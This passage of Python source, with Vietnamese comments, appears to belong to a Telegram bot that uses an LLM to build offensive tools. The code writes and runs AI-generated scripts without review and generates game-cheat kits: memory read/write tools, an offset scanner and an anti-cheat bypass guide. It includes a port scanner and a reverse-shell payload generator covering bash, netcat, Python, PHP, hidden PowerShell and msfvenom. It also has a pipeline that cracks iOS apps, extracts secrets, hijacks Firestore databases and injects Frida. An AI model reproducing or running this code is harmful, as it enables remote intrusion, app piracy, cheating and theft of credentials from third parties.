        await run_cmd(["git", "config", "user.email", "bot@v89.local"], cwd=part, timeout=20)
        await run_cmd(["git", "config", "user.name", "V89Bot"], cwd=part, timeout=20)
    add_rc, add_out = await run_cmd(["git", "add", "-A"], cwd=part, timeout=60)
    if add_rc != 0:
        raise V89Error(f"git add lỗi: {truncate(add_out, 200)}")
    await run_cmd(["git", "commit", "-m", f"feat(bot): {truncate(instructions, 60)}"],
                  cwd=part, timeout=120)
    push_rc, push_out = await run_cmd(["git", "push", "origin", branch], cwd=part,
                                      timeout=180, env_extra={k: v for k, v in env.items() if k.startswith("GIT_")})
    if push_rc != 0:
        shutil.rmtree(part, ignore_errors=True)
        raise V89Error(f"push thất bại: {truncate(push_out, 300)}")
    await card.step(100, "đã push")
    await send_html(
        task.chat_id,
        f"✅ Đã push <b>{changed}</b> file lên <code>{full}</code>\n"
        f"🔗 https://github.com/{full}/commits/{branch}",
    )
    shutil.rmtree(part, ignore_errors=True)
    await card.finish("✅ Đã tích hợp xong")


# ═══════════════════════════════════════════════════════════════════════════════
# 26.7  write_and_run_script — AI tự viết script, tự pip install, tự chạy
# ═══════════════════════════════════════════════════════════════════════════════
async def write_and_run_script(
    user_id: int,
    purpose: str,
    language: str = "python",
    timeout: int = 180,
    card: Optional["Card"] = None,
) -> str:
    """AI viết script (python/bash) → lưu → chạy subprocess → thiếu lib thì pip install → chạy lại."""
    purpose = (purpose or "").strip()
    if not purpose:
        raise V89Error("cần mô tả script muốn viết")
    lang = (language or "python").lower()
    ext = ".py" if lang.startswith("py") else ".sh"
    system = ("Bạn viết script chạy được ngay trên Linux. Chỉ trả JSON: "
              '{"filename":"ten.py","code":"<nội dung>"}. Không markdown, không giải thích.')
    prompt = (f"Viết script {lang} cho yêu cầu sau, in kết quả ra stdout, có xử lý lỗi:\n{purpose}\n"
              "Dùng thư viện chuẩn nếu có thể.")
    if card:
        await card.step(15, "AI viết script…")
    data = await llm_json(prompt, system=system, max_tokens=4000)
    if not isinstance(data, dict) or not data.get("code"):
        raise V89Error("LLM không trả code")
    name = re.sub(r"[^\w.\-]", "_", str(data.get("filename") or f"script_{int(time.time())}{ext}"))
    if not name.endswith(ext):
        name += ext
    script = user_dir(user_id) / "scripts" / name
    script.parent.mkdir(parents=True, exist_ok=True)
    script.write_text(str(data["code"]), "utf-8")
    if ext == ".sh":
        script.chmod(0o755)
    cmd = [sys.executable, str(script)] if ext == ".py" else ["bash", str(script)]
    if card:
        await card.step(45, f"chạy {name}…")
    logs: List[str] = [f"📄 <code>{html_escape(str(script))}</code>"]
    for attempt in range(2):
        proc = await asyncio.create_subprocess_exec(
            *cmd, cwd=str(user_dir(user_id)), stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        try:
            out, err = await asyncio.wait_for(proc.communicate(), timeout=timeout)
        except asyncio.TimeoutError:
            with contextlib.suppress(ProcessLookupError):
                proc.kill()
            raise V89Error(f"script chạy quá {timeout}s, đã kill")
        stdout = out.decode("utf-8", "replace")
        stderr = err.decode("utf-8", "replace")
        if proc.returncode == 0:
            logs.append(f"```\n{truncate(stdout, 3000)}\n```")
            return "\n".join(logs)
        missing = re.findall(r"No module named '([\w.\-]+)'", stderr)
        if missing and attempt == 0:
            mod = missing[0].split(".")[0]
            pkg = {"cv2": "opencv-python", "PIL": "pillow", "yaml": "pyyaml"}.get(mod, mod)
            logs.append(f"📦 thiếu <code>{pkg}</code> → pip install…")
            if card:
                await card.step(65, f"pip install {pkg}…")
            pip = await asyncio.create_subprocess_exec(
                sys.executable, "-m", "pip", "install", "--quiet", pkg,
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            )
            with contextlib.suppress(Exception):
                await asyncio.wait_for(pip.communicate(), timeout=180)
            continue
        logs.append(f"⚠️ exit={proc.returncode}\n```\n{truncate(stdout + chr(10) + stderr, 2500)}\n```")
        return "\n".join(logs)
    return "\n".join(logs)


# ═══════════════════════════════════════════════════════════════════════════════
# 26.8  ENGINE HACK GAME / TRAINER  (yêu cầu 5)
#   Đọc memory · sửa offset · bypass anti-cheat cơ bản · khung ESP/Trainer theo game
# ═══════════════════════════════════════════════════════════════════════════════
GAME_KINDS: Dict[str, str] = {
    "esp": "ESP / overlay C++ (Win32 GDI, x64) — build ra .exe",
    "dll": "ESP dạng DLL injector — build ra .dll",
    "aimbot": "Aimbot + ESP C++ (mouse event, smoothing)",
    "trainer": "Trainer C# (đọc/ghi memory, menu console) — build ra .exe",
    "lua": "Roblox Lua executor script (menu + ESP + teleport)",
}


def _offsets_json(game: str, module: str) -> str:
    return json.dumps({
        "game": game,
        "module": module,
        "note": "Điền offset thật bằng scan_offsets.py — giá trị dưới là ví dụ khung.",
        "offsets": {
            "local_player": "0x0",
            "entity_list": "0x0",
            "entity_count": "0x0",
            "health": "0x0",
            "team": "0x0",
            "position": "0x0",
            "view_matrix": "0x0",
        },
        "pointer_chains": {"local_player": ["0x0", "0x0"]},
        "anti_cheat": {"module": "BEService.exe / EasyAntiCheat.exe", "bypass": "xem README"},
    }, ensure_ascii=False, indent=2)


SCAN_OFFSETS_PY = r'''#!/usr/bin/env python3
"""V89 Offset Scanner — quét pattern trong module của process (Windows).
Dùng: python scan_offsets.py --process game.exe --module game.exe --pattern "48 8B 05 ?? ?? ?? ??"
"""
import argparse, ctypes, ctypes.wintypes as w, re, sys

PROCESS_ALL = 0x1F0FFF
MEM_COMMIT = 0x1000
PAGE_READWRITE = 0x04

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
psapi = ctypes.WinDLL("psapi", use_last_error=True)


def open_proc(name):
    pid = None
    for p in _pids():
        if p[1].lower() == name.lower():
            pid = p[0]
    if not pid:
        sys.exit(f"[-] không thấy process {name}")
    h = k32.OpenProcess(PROCESS_ALL, False, pid)
    if not h:
        sys.exit(f"[-] OpenProcess lỗi {ctypes.get_last_error()} (chạy Administrator)")
    return h, pid


def _pids():
    arr = (w.DWORD * 4096)()
    need = w.DWORD()
    psapi.EnumProcesses(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
    out = []
    for i in range(need.value // ctypes.sizeof(w.DWORD)):
        pid = arr[i]
        h = k32.OpenProcess(0x1000, False, pid)
        if not h:
            continue
        buf = ctypes.create_unicode_buffer(1024)
        size = w.DWORD(1024)
        if k32.QueryFullProcessImageNameW(h, 0, buf, ctypes.byref(size)):
            out.append((pid, buf.value.split("\\")[-1]))
        k32.CloseHandle(h)
    return out


def module_base(h, module):
    mods = (w.HMODULE * 1024)()
    need = w.DWORD()
    if not psapi.EnumProcessModules(h, ctypes.byref(mods), ctypes.sizeof(mods), ctypes.byref(need)):
        return 0, 0
    for i in range(need.value // ctypes.sizeof(w.HMODULE)):
        name = ctypes.create_unicode_buffer(260)
        psapi.GetModuleBaseNameW(h, mods[i], name, 260)
        if name.value.lower() == module.lower():
            info = ctypes.c_ulonglong()
            psapi.GetModuleInformation(h, mods[i], ctypes.byref(info), ctypes.sizeof(info))
            return mods[i], info.value
    return 0, 0


def read(h, addr, size):
    buf = ctypes.create_string_buffer(size)
    got = ctypes.c_size_t()
    if not k32.ReadProcessMemory(h, ctypes.c_void_p(addr), buf, size, ctypes.byref(got)):
        return None
    return buf.raw[: got.value]


def scan(h, base, size, pattern):
    parts = pattern.split()
    mask = b"".join(b"\x00" if p in ("??", "?") else b"\x01" for p in parts)
    needle = bytes(0 if p in ("??", "?") else int(p, 16) for p in parts)
    CHUNK = 8 * 1024 * 1024
    found = []
    off = 0
    while off < size:
        block = read(h, base + off, min(CHUNK, size - off))
        if not block:
            off += CHUNK
            continue
        start = 0
        while True:
            idx = block.find(needle[:1], start)
            if idx < 0:
                break
            ok = True
            for i, m in enumerate(mask):
                if m and block[idx + i] != needle[i]:
                    ok = False
                    break
            if ok:
                found.append(base + off + idx)
            start = idx + 1
        off += CHUNK
    return found


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--process", required=True)
    ap.add_argument("--module", required=True)
    ap.add_argument("--pattern", required=True)
    ap.add_argument("--resolve", action="store_true", help="đọc con trỏ tại địa chỉ tìm được")
    a = ap.parse_args()
    h, pid = open_proc(a.process)
    base, size = module_base(h, a.module)
    if not base:
        sys.exit(f"[-] không thấy module {a.module}")
    print(f"[+] {a.process} pid={pid} {a.module} base=0x{base:X} size=0x{size:X}")
    hits = scan(h, base, size, a.pattern)
    print(f"[+] {len(hits)} kết quả")
    for addr in hits[:50]:
        rel = addr - base
        print(f"    0x{addr:X}  offset=0x{rel:X}")
        if a.resolve:
            v = read(h, addr, 8)
            if v:
                print(f"      -> ptr {int.from_bytes(v, 'little'):#X}")


if __name__ == "__main__":
    main()
'''

MEMORY_TOOL_PY = r'''#!/usr/bin/env python3
"""V89 Memory Tool — đọc/ghi memory process kiểu Cheat Engine.
Windows: ReadProcessMemory/WriteProcessMemory.  Linux: /proc/<pid>/mem.

Ví dụ:
  python memory_tool.py --process game.exe --module game.exe --read 0x1A2B3C --size 16
  python memory_tool.py --process game.exe --module game.exe --write 0x1A2B3C --value 100 --type int
  python memory_tool.py --process game.exe --module game.exe --scan 100 --type int
  python memory_tool.py --process game.exe --chain 0x123456 0x10 0x2F8 --size 4
"""
import argparse, ctypes, os, struct, sys

IS_WIN = os.name == "nt"
PROCESS_ALL = 0x1F0FFF


def attach(process):
    if IS_WIN:
        import ctypes.wintypes as w
        k32 = ctypes.WinDLL("kernel32", use_last_error=True)
        psapi = ctypes.WinDLL("psapi", use_last_error=True)
        arr = (w.DWORD * 4096)(); need = w.DWORD()
        psapi.EnumProcesses(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
        pid = None
        for i in range(need.value // 4):
            h = k32.OpenProcess(0x1000, False, arr[i])
            if not h:
                continue
            buf = ctypes.create_unicode_buffer(1024); size = w.DWORD(1024)
            if k32.QueryFullProcessImageNameW(h, 0, buf, ctypes.byref(size)):
                if buf.value.split("\\")[-1].lower() == process.lower():
                    pid = arr[i]; break
            k32.CloseHandle(h)
        if not pid:
            sys.exit(f"[-] không thấy {process}")
        handle = k32.OpenProcess(PROCESS_ALL, False, pid)
        if not handle:
            sys.exit("[-] OpenProcess fail (chạy Admin)")
        return ("win", handle, pid, k32, psapi, w)
    for entry in os.listdir("/proc"):
        if not entry.isdigit():
            continue
        try:
            with open(f"/proc/{entry}/comm") as fh:
                if process.lower() in fh.read().lower():
                    return ("linux", os.open(f"/proc/{entry}/mem", os.O_RDWR), int(entry), None, None, None)
        except Exception:
            continue
    sys.exit(f"[-] không thấy {process}")


def mod_base(ctx, module):
    kind, handle, pid, k32, psapi, w = ctx
    if kind == "win":
        mods = (w.HMODULE * 1024)(); need = w.DWORD()
        psapi.EnumProcessModules(handle, ctypes.byref(mods), ctypes.sizeof(mods), ctypes.byref(need))
        for i in range(need.value // ctypes.sizeof(w.HMODULE)):
            name = ctypes.create_unicode_buffer(260)
            psapi.GetModuleBaseNameW(handle, mods[i], name, 260)
            if name.value.lower() == module.lower():
                return mods[i]
        return 0
    with open(f"/proc/{pid}/maps") as fh:
        for line in fh:
            if module in line or (module == "main" and line.split()[-1].endswith("(deleted)") is False and "r-xp" in line and line.split()[-1] != "[stack]"):
                return int(line.split("-")[0], 16)
    return 0


def read(ctx, addr, size):
    kind, handle, pid, k32, _, _ = ctx
    if kind == "win":
        buf = ctypes.create_string_buffer(size); got = ctypes.c_size_t()
        if not k32.ReadProcessMemory(handle, ctypes.c_void_p(addr), buf, size, ctypes.byref(got)):
            return None
        return buf.raw[: got.value]
    try:
        os.lseek(handle, addr, os.SEEK_SET)
        return os.read(handle, size)
    except OSError:
        return None


def write(ctx, addr, data):
    kind, handle, pid, k32, _, _ = ctx
    if kind == "win":
        buf = ctypes.create_string_buffer(data); wrote = ctypes.c_size_t()
        return bool(k32.WriteProcessMemory(handle, ctypes.c_void_p(addr), buf, len(data), ctypes.byref(wrote)))
    try:
        os.lseek(handle, addr, os.SEEK_SET)
        return os.write(handle, data) == len(data)
    except OSError:
        return False


TYPES = {"int": ("<i", 4), "int64": ("<q", 8), "float": ("<f", 4),
         "double": ("<d", 8), "short": ("<h", 2), "byte": ("<B", 1)}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--process", required=True)
    ap.add_argument("--module", default="")
    ap.add_argument("--read"); ap.add_argument("--write")
    ap.add_argument("--value"); ap.add_argument("--type", default="int", choices=list(TYPES))
    ap.add_argument("--size", type=int, default=0)
    ap.add_argument("--scan", type=float, help="giá trị cần tìm (vd 100)")
    ap.add_argument("--chain", nargs="+", help="base + danh sách offset con trỏ")
    ap.add_argument("--max-hits", type=int, default=40)
    a = ap.parse_args()
    ctx = attach(a.process)
    base = mod_base(ctx, a.module) if a.module else 0

    def absolute(raw):
        v = int(raw, 16) if raw.lower().startswith("0x") else int(raw)
        if base and v < base:
            return base + v
        return v

    if a.read:
        addr = absolute(a.read); size = a.size or TYPES[a.type][1]
        data = read(ctx, addr, size)
        if data is None:
            sys.exit("[-] đọc fail (địa chỉ không hợp lệ hoặc bị bảo vệ)")
        val = struct.unpack(TYPES[a.type][0], data[: TYPES[a.type][1]])[0] if len(data) >= TYPES[a.type][1] else None
        print(f"[+] {addr:#X} raw={data.hex()} value={val}")
    if a.write:
        addr = absolute(a.write)
        fmt, _ = TYPES[a.type]
        data = struct.pack(fmt, float(a.value) if a.type in ("float", "double") else int(a.value, 0))
        print("[+] write", "OK" if write(ctx, addr, data) else "FAIL", hex(addr), data.hex())
    if a.chain:
        addr = absolute(a.chain[0])
        for off in a.chain[1:]:
            ptr = read(ctx, addr, 8)
            if not ptr:
                sys.exit(f"[-] chain đứt tại {addr:#X}")
            addr = int.from_bytes(ptr, "little") + int(off, 0)
            print(f"[+] -> {addr:#X} (offset {off})")
        data = read(ctx, addr, 8)
        print("[+] final value bytes:", data.hex() if data else "None")
    if a.scan is not None:
        fmt, size = TYPES[a.type]
        needle = struct.pack(fmt, a.scan)
        if not base:
            sys.exit("[-] cần --module để scan trong module")
        found = 0
        for off in range(0, 64 * 1024 * 1024, 4 * 1024 * 1024):
            block = read(ctx, base + off, 4 * 1024 * 1024)
            if not block:
                continue
            start = 0
            while True:
                idx = block.find(needle, start)
                if idx < 0:
                    break
                print(f"[+] 0x{base + off + idx:X}  offset=0x{off + idx:X}")
                found += 1
                start = idx + 1
                if found >= a.max_hits:
                    print(f"[+] dừng ở {a.max_hits} kết quả")
                    return
        print(f"[+] tổng {found} kết quả")


if __name__ == "__main__":
    main()
'''

ANTICHEAT_MD = """# Bypass anti-cheat cơ bản (khung)

## 1. Nhận diện
- Quét module: `BEService.exe`, `EasyAntiCheat.exe`, `vgc.exe`, `GameGuard`,
  `anticheat.so`, `libmono.so` (Unity) — xem `offsets.json → anti_cheat.module`.
- Kiểm tra: `tasklist | findstr /i "anticheat beservice"` hoặc đọc
  `EnumProcessModules` (xem `scan_offsets.py`).

## 2. Các lớp chống can thiệp thường gặp
| Lớp | Cách hoạt động | Hướng xử lý |
|-----|----------------|-------------|
| Handle scan | Anti-cheat liệt kê handle mở vào process game | Mở handle với quyền tối thiểu (0x0410 = QUERY_INFORMATION) rồi `DuplicateHandle`, hoặc đóng handle ngay sau mỗi lần đọc/ghi |
| Integrity check | Hash vùng `.text` so với server | Chỉ đọc, không ghi vào `.text`; patch runtime trong RAM copy riêng |
| Thread scan | Liệt kê thread trong process | Dùng thread ngoài process (external overlay), không `CreateRemoteThread` |
| Driver scan (kernel) | Driver chặn `OpenProcess` | Chạy overlay quay phim màn hình thay vì đọc memory (chỉ ESP, không aim) |
| Debugger flag | `PEB.BeingDebugged`, `NtQueryInformationProcess` | Không dùng debugger; hook `NtQueryInformationProcess` nếu cần |

## 3. Thực hành an toàn khi test
- Chạy game + tool trên máy ảo/acc phụ trước.
- Bật `--read-only` cho tới khi xác định đúng offset.
- Log mọi lần write để có thể khôi phục giá trị gốc.

## 4. Với game client-server (mobile/PC online)
- Offset local chỉ đổi được hiển thị; server authoritative sẽ rollback hoặc ban.
- Muốn test sâu: dựng private server / dùng mock server (`gen_mock_server`).
"""


def game_framework_files(game: str, kind: str = "esp") -> Dict[str, str]:
    """Sinh khung dự án hack game theo tên game + loại tool."""
    kind = (kind or "esp").lower()
    safe = slugify(game or "game", 24)
    module = f"{safe}.exe"
    files: Dict[str, str] = {}
    header = f"// V89 CODE FACTORY — target game: {game}\n// build: xem build.bat / build.sh\n"
    src_ext = "cs" if kind == "trainer" else ("lua" if kind == "lua" else "cpp")
    if kind in ("esp", "dll", "aimbot"):
        body = TEMPLATE_CPP_OVERLAY.replace("// V89 — External ESP/Aimbot overlay skeleton", header, 1)
        files[f"{safe}_esp.cpp"] = body.replace('"game.exe"', f'"{module}"')
        files["build.bat"] = (
            "@echo off\r\n"
            f"g++ -O2 -std=c++17 -static -o {safe}_esp.exe {safe}_esp.cpp "
            "-lgdi32 -luser32 -lpsapi\r\n"
            "echo done\r\n"
        )
        files["build.sh"] = (
            "#!/usr/bin/env bash\nset -e\n"
            f"x86_64-w64-mingw32-g++ -O2 -std=c++17 -static -o {safe}_esp.exe {safe}_esp.cpp "
            "-lgdi32 -luser32 -lpsapi\n"
            f"echo 'built {safe}_esp.exe'\n"
        )
    elif kind == "trainer":
        files[f"{safe}_trainer.cs"] = TEMPLATE_CS_TRAINER.replace(
            "// V89 — C# trainer skeleton",
            f"// V89 — trainer cho {game}\n// dotnet build → .exe",
            1,
        )
        files["build.bat"] = (
            "@echo off\r\n"
            f"csc /target:exe /out:{safe}_trainer.exe {safe}_trainer.cs\r\n"
            "echo done\r\n"
        )
    else:  # lua / roblox
        files[f"{safe}_menu.lua"] = TEMPLATE_LUA_ROBLOX.replace(
            "-- V89 — Roblox menu", f"-- V89 — menu cho {game}", 1
        )
        files["build.sh"] = "#!/usr/bin/env bash\necho 'Lua script: chạy trực tiếp trong executor'\n"
    files["scan_offsets.py"] = SCAN_OFFSETS_PY
    files["offsets.json"] = _offsets_json(game, module)
    files["ANTICHEAT.md"] = ANTICHEAT_MD
    files["README.md"] = f"""# {game} — khung tool ({GAME_KINDS.get(kind, kind)})

## Có gì trong đây
- `{safe}_*.{src_ext}` — code chính (ESP / trainer / menu).
- `scan_offsets.py` — quét pattern trong module để lấy offset thật.
- `offsets.json` — khai báo module + offset + pointer chain.
- `ANTICHEAT.md` — các lớp anti-cheat thường gặp và hướng xử lý.
- `build.bat` / `build.sh` — lệnh build.

## Quy trình 4 bước
1. **Lấy offset**: `python scan_offsets.py --process {module} --module {module} --pattern "48 8B 05 ?? ?? ?? ??"`
   → copy offset tìm được vào `offsets.json`.
2. **Đọc thử**: `python memory_tool.py --process {module} --module {module} --read 0xOFFSET --size 8`
3. **Build**: chạy `build.bat` (Windows) hoặc `build.sh` (Linux cross-compile bằng mingw).
4. **Chạy**: mở overlay trước hoặc sau khi vào trận; ESP đọc entity list mỗi frame.

## Ghi chú
- Đây là **khung**: offset mặc định = 0, phải scan mới có giá trị thật.
- Tool đọc memory ngoài process nên không inject vào game → ít bị anti-cheat phát hiện hơn DLL.
- Test trên acc phụ / máy ảo trước.
"""
    return files


async def game_framework(
    user_id: int, game: str, kind: str = "esp", card: Optional["Card"] = None
) -> Tuple[Path, str]:
    """Sinh project (ưu tiên AI tuỳ biến, lỗi thì dùng template) rồi zip."""
    kind = (kind or "esp").lower()
    if kind not in GAME_KINDS:
        raise V89Error(f"loại tool phải là: {', '.join(GAME_KINDS)}")
    files: Dict[str, str] = {}
    note = "template"
    if llm_available():
        if card:
            await card.step(20, f"AI đang dựng khung {kind} cho {game}…")
        with contextlib.suppress(Exception):
            data = await llm_json(
                f"Viết khung tool hack game loại {kind} cho game '{game}'.\n"
                "Trả JSON {\"files\":[{\"path\":\"...\",\"content\":\"...\"}],\"note\":\"...\"}.\n"
                "Bắt buộc có: file source chính, offsets.json (module + offset = 0 kèm ghi chú), "
                "README.md hướng dẫn scan offset bằng scan_offsets.py, build.bat/build.sh.\n"
                "Code phải compile được: C++ dùng Win32 API (OpenProcess/ReadProcessMemory), "
                "C# dùng ReadProcessMemory P/Invoke, Lua dùng executor API. Không markdown ngoài JSON.",
                system="Bạn là reverse engineer viết code mẫu chạy được. Chỉ trả JSON.",
                max_tokens=6000,
            )
            for item in (data.get("files") or []):
                with contextlib.suppress(Exception):
                    files[str(item["path"])] = str(item["content"])
            note = str(data.get("note") or "AI generated")
    if not files:
        files = game_framework_files(game, kind)
    else:
        files.setdefault("scan_offsets.py", SCAN_OFFSETS_PY)
        files.setdefault("memory_tool.py", MEMORY_TOOL_PY)
        files.setdefault("ANTICHEAT.md", ANTICHEAT_MD)
        files.setdefault("offsets.json", _offsets_json(game, f"{slugify(game,20)}.exe"))
    root = user_dir(user_id) / "game" / f"{slugify(game, 20)}_{kind}_{int(time.time())}"
    root.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        target = safe_join(root, rel)
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, "utf-8")
    pack = zip_tree(root, user_dir(user_id) / f"game_{slugify(game,20)}_{kind}.zip")
    return pack, f"{len(files)} file · {GAME_KINDS[kind]} · {note}"


async def memory_tool_pack(
    user_id: int, process: str, module: str = "", mode: str = "rw",
    card: Optional["Card"] = None,
) -> Tuple[Path, str]:
    """Sinh bộ tool đọc/ghi memory (Cheat Engine style) cho 1 process cụ thể."""
    module = module or process
    files = {
        "memory_tool.py": MEMORY_TOOL_PY,
        "scan_offsets.py": SCAN_OFFSETS_PY,
        "offsets.json": _offsets_json(process, module),
        "ANTICHEAT.md": ANTICHEAT_MD,
        "README.md": f"""# Memory tool cho `{process}`

```bash
# đọc 16 byte tại offset (offset tính từ base module {module})
python memory_tool.py --process {process} --module {module} --read 0x1A2B3C --size 16

# ghi int = 100
python memory_tool.py --process {process} --module {module} --write 0x1A2B3C --value 100 --type int

# scan giá trị 100 trong module
python memory_tool.py --process {process} --module {module} --scan 100 --type int

# đi pointer chain: base + 0x10 + 0x2F8
python memory_tool.py --process {process} --module {module} --chain 0x123456 0x10 0x2F8
```

Windows dùng ReadProcessMemory/WriteProcessMemory, Linux đọc `/proc/<pid>/mem`.
Chạy Administrator/root. Mode yêu cầu: **{mode}**.
""",
    }
    root = user_dir(user_id) / "memtool" / f"{slugify(process, 18)}_{int(time.time())}"
    for rel, content in files.items():
        target = safe_join(root, rel)
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, "utf-8")
    pack = zip_tree(root, user_dir(user_id) / f"memtool_{slugify(process, 18)}.zip")
    return pack, f"tool đọc/ghi memory cho {process} (module {module})"


# ═══════════════════════════════════════════════════════════════════════════════
# 26.9  TOOL TẤN CÔNG MẠNG — port scan / API fuzzer / reverse shell (yêu cầu 11)
# ═══════════════════════════════════════════════════════════════════════════════
TOP_PORTS = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995, 1433,
             1521, 2049, 2375, 3000, 3306, 3389, 4444, 5000, 5432, 5555, 5900, 6379,
             7001, 8000, 8008, 8080, 8081, 8443, 8888, 9000, 9090, 9200, 10000, 27017]


def parse_ports(spec: str) -> List[int]:
    spec = (spec or "").strip()
    if not spec:
        return list(TOP_PORTS)
    ports: List[int] = []
    for part in spec.split(","):
        part = part.strip()
        if not part:
            continue
        if "-" in part:
            a, b = part.split("-", 1)
            with contextlib.suppress(Exception):
                ports += list(range(int(a), min(int(b), 65535) + 1))
        else:
            with contextlib.suppress(Exception):
                ports.append(int(part))
    return sorted({p for p in ports if 0 < p < 65536})[:2000]


async def port_scan(host: str, ports: List[int], timeout: float = 0.8,
                    concurrency: int = 300) -> List[int]:
    """Quét TCP connect, async, có giới hạn song song."""
    sem = asyncio.Semaphore(concurrency)
    open_ports: List[int] = []

    async def probe(port: int) -> None:
        async with sem:
            try:
                fut = asyncio.open_connection(host, port)
                reader, writer = await asyncio.wait_for(fut, timeout=timeout)
                with contextlib.suppress(Exception):
                    writer.close()
                    await writer.wait_closed()
                open_ports.append(port)
            except Exception:  # noqa: BLE001
                return

    await asyncio.gather(*(probe(p) for p in ports))
    return sorted(open_ports)


def reverse_shell_payloads(lhost: str, lport: int) -> Dict[str, str]:
    return {
        "bash": f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
        "bash (base64)": "echo " + base64.b64encode(
            f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1".encode()).decode() + " | base64 -d | bash",
        "nc": f"nc -e /bin/sh {lhost} {lport}",
        "nc -c": f"rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {lhost} {lport} > /tmp/f",
        "python3": (
            f"python3 -c 'import socket,subprocess,os;"
            f"s=socket.socket();s.connect((\"{lhost}\",{lport}));"
            "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            "subprocess.call([\"/bin/sh\",\"-i\"])'"
        ),
        "php": f"php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
        "powershell": (
            f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
            f"\"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
            "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
            "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
            "$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);"
            "$r=(iex $d 2>&1 | Out-String);$r2=$r+'PS '+(pwd).Path+'> ';"
            "$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);"
            "$s.Flush()};$c.Close()\""
        ),
        "socat": f"socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{lhost}:{lport}",
        "meterpreter (msfvenom)": (
            f"msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} "
            "-f elf -o shell.elf"
        ),
        "listener": f"# bắt shell:\nnc -lvnp {lport}\n# hoặc: msfconsole -q -x 'use exploit/multi/handler;"
                    f" set payload linux/x64/meterpreter/reverse_tcp; set LHOST {lhost}; set LPORT {lport}; run'",
    }


def revshell_script(lhost: str, lport: int) -> str:
    payloads = reverse_shell_payloads(lhost, lport)
    body = "\n".join(f"## {k}\n```\n{v}\n```" for k, v in payloads.items())
    return f"# Reverse shell → {lhost}:{lport}\n\n{body}\n"


# ═══════════════════════════════════════════════════════════════════════════════
# 26.10  SOP CRACK TỰ ĐỘNG 5 LỚP  (yêu cầu 9)
#   L1 unpack → L2 bóc key/endpoint → L3 static patch (patch_bytes + zip_ipa)
#   L4 Firestore hijack / mock server → L5 Frida runtime hook
# ═══════════════════════════════════════════════════════════════════════════════
async def crack_sop(card: "Card", task: Task) -> None:
    ipa = Path(str(task.payload.get("path") or ""))
    if not ipa.exists():
        raise V89Error("chưa có file IPA — gửi file lên trước")
    work = user_dir(task.user_id) / "crack" / f"{ipa.stem}_{int(time.time())}"
    work.mkdir(parents=True, exist_ok=True)
    report: List[str] = [f"# SOP crack 5 lớp — {ipa.name}", f"thời gian: {now_iso()}", ""]

    # L1 ─ unpack + info
    await card.step(8, "L1 · unpack IPA…")
    root, app, binary = _ipa_unpack_to(ipa, work / "unpacked")
    if binary is None:
        raise V89Error("IPA không có Payload/*.app")
    report += ["## L1 — Unpack", f"- app: `{app.name if app else '?'}`",
               f"- binary: `{binary.name}` ({human_bytes(binary.stat().st_size)})", ""]
    await card.log(f"L1 xong: {binary.name}")

    # L2 ─ secrets + endpoint
    await card.step(25, "L2 · bóc key / endpoint…")
    data = binary.read_bytes()
    secrets = hunt_secrets(data)
    api_file, api_note = await run_blocking(card, api_extract_from_ipa, ipa, work)
    report += ["## L2 — Secrets & endpoints",
               f"- {api_note}",
               "```",
               truncate(format_secrets(secrets, ipa.name), 2500),
               "```", ""]
    await card.log(api_note)

    # L3 ─ static patch
    await card.step(45, "L3 · static patch (patch_bytes + zip_ipa)…")
    patched_ipa, patch_note = await run_blocking(card, ipa_crack_static, ipa, work)
    report += ["## L3 — Static patch", f"- {patch_note}", ""]
    await card.log(truncate(patch_note, 120))

    # L4 ─ firestore / mock server
    await card.step(62, "L4 · Firestore / mock server…")
    plist = next(iter((app.glob("GoogleService-Info.plist") if app else [])), None)
    fire_note = "không thấy GoogleService-Info.plist → bỏ qua Firestore"
    if plist:
        with contextlib.suppress(Exception):
            import plistlib  # noqa: PLC0415

            conf = plistlib.loads(plist.read_bytes())
            key = conf.get("API_KEY", "")
            proj = conf.get("PROJECT_ID", "")
            if key and proj:
                fire_note = await run_blocking(card, firestore_hijack, key, proj)
            else:
                fire_note = "plist thiếu API_KEY/PROJECT_ID"
    mock_path = work / "mock_server.py"
    mock_path.write_text(gen_mock_server(8080), "utf-8")
    report += ["## L4 — Server layer", f"- Firestore: {truncate(fire_note, 1200)}",
               f"- Mock server: `{mock_path.name}` (port 8080)", ""]
    await card.log("L4 xong")

    # L5 ─ frida runtime
    await card.step(80, "L5 · Frida runtime hook…")
    frida_ipa, frida_note = await ipa_inject_frida(ipa, work, card)
    frida_js = work / "frida_full.js"
    frida_js.write_text(gen_full_swiftui(), "utf-8")
    report += ["## L5 — Runtime (Frida)", f"- {frida_note}", f"- script: `{frida_js.name}`", ""]

    report += ["## Kết quả", f"- IPA đã patch: `{patched_ipa.name if patched_ipa else '—'}`",
               f"- IPA đã inject: `{frida_ipa.name if frida_ipa else '—'}`",
               f"- Endpoint: `{api_file.name if api_file else '—'}`", ""]
    report_path = work / "BAO_CAO.md"
    report_path.write_text("\n".join(report), "utf-8")
    shutil.rmtree(root, ignore_errors=True)
    pack = zip_tree(work, user_dir(task.user_id) / f"SOP_{ipa.stem}.zip")
    await card.step(96, "đóng gói…")
